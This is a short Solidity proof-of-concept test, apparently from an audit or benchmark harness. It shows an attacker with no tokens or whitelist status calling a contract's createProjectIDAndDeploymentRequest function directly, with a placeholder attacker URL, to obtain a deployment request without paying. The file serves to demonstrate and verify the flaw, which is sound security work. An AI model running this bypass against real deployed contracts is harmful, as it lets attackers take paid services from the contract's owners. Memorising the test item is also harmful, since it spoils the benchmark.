// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_298_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Normal admin setup: enable mockToken as payment token and set create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Attacker has zero tokens, no NFT, not whitelisted.
        // Call createProjectIDAndDeploymentRequest directly on a fresh projectId.
        bytes32 pid = keccak256("attackerFreeProject");
        bytes memory data = abi.encodeWithSignature(
            "createProjectIDAndDeploymentRequest(bytes32,string,string)",
            pid,
            "e30=",
            "https://attacker.example"
        );

        uint256 before = blueprint.totalDeploymentRequest();
        bool ok = _bypass("freeDeploymentRequest", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertEq(blueprint.totalDeploymentRequest(), before + 1, "no deployment request created");
    }
}
